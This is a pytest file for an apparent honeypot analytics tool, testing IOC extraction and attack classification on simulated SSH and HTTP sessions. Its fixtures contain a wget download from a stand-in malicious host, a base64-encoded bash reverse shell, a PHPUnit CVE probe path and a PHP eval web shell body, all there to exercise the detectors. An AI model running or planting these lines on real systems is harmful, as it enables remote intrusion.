import json
import pytest
from core.models import SessionModel, ProtocolEnum, SessionStatusEnum, TTPCategoryEnum, IOCTypeEnum
from analytics.ioc_extractor import IOCExtractor
from analytics.ttp_classifier import TTPClassifier

def test_ioc_extraction_credentials_and_urls():
    transcript = """
[AUTH_ATTEMPT] username=admin password=SecretP@ssw0rd!
[CMD] wget http://malicious-domain.xyz/shell.sh
[CMD] echo YmFzaCAtaSA+JiAvZGV2L3RjcC8xMC4wLjAuMS80NDQ0IDA+JjE=
"""
    session = SessionModel(
        protocol=ProtocolEnum.SSH,
        source_ip="192.168.1.50",
        raw_transcript=transcript,
        status=SessionStatusEnum.CLOSED
    )

    iocs = IOCExtractor.extract(session)
    ioc_types = [i.ioc_type for i in iocs]
    ioc_values = [i.value for i in iocs]

    assert IOCTypeEnum.CREDENTIAL in ioc_types
    assert "admin:SecretP@ssw0rd!" in ioc_values
    assert any("http://malicious-domain.xyz/shell.sh" in v for v in ioc_values)

def test_ttp_rule_classification():
    # 1. Credential Stuffing test
    ssh_transcript = "[AUTH_ATTEMPT] username=u1 password=p1\n[AUTH_ATTEMPT] username=u2 password=p2\n[AUTH_ATTEMPT] username=u3 password=p3"
    sess1 = SessionModel(protocol=ProtocolEnum.SSH, source_ip="10.0.0.1", raw_transcript=ssh_transcript)
    iocs1 = IOCExtractor.extract(sess1)
    class1 = TTPClassifier.classify(sess1, iocs1)
    assert class1.ttp_category == TTPCategoryEnum.CREDENTIAL_STUFFING
    assert class1.rule_id == "RULE_CRED_STUFFING_V1"

    # 2. Known CVE Probe test
    cve_transcript = json.dumps({"path": "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php", "headers": {"User-Agent": "curl/7.68.0"}})
    sess2 = SessionModel(protocol=ProtocolEnum.HTTP, source_ip="10.0.0.2", raw_transcript=cve_transcript)
    iocs2 = IOCExtractor.extract(sess2)
    class2 = TTPClassifier.classify(sess2, iocs2)
    assert class2.ttp_category == TTPCategoryEnum.KNOWN_CVE_PROBE

    # 3. Recon Scanner test
    scanner_transcript = json.dumps({"path": "/robots.txt", "user_agent": "nmap script engine"})
    sess3 = SessionModel(protocol=ProtocolEnum.HTTP, source_ip="10.0.0.3", raw_transcript=scanner_transcript)
    iocs3 = IOCExtractor.extract(sess3)
    class3 = TTPClassifier.classify(sess3, iocs3)
    assert class3.ttp_category == TTPCategoryEnum.RECON_SCAN

    # 4. Web Shell Upload Attempt test
    webshell_transcript = json.dumps({
        "method": "POST",
        "path": "/shell.php",
        "headers": {"User-Agent": "python-requests/2.28.0"},
        "body": "<?php eval(base64_decode('aW1wb3J0IG9z')); ?>",
        "user_agent": "python-requests/2.28.0",
        "query_string": ""
    })
    sess4 = SessionModel(protocol=ProtocolEnum.HTTP, source_ip="10.0.0.4", raw_transcript=webshell_transcript)
    iocs4 = IOCExtractor.extract(sess4)
    class4 = TTPClassifier.classify(sess4, iocs4)
    assert class4.ttp_category == TTPCategoryEnum.WEB_SHELL_ATTEMPT
    assert class4.rule_id == "RULE_WEBSHELL_UPLOAD_POST"

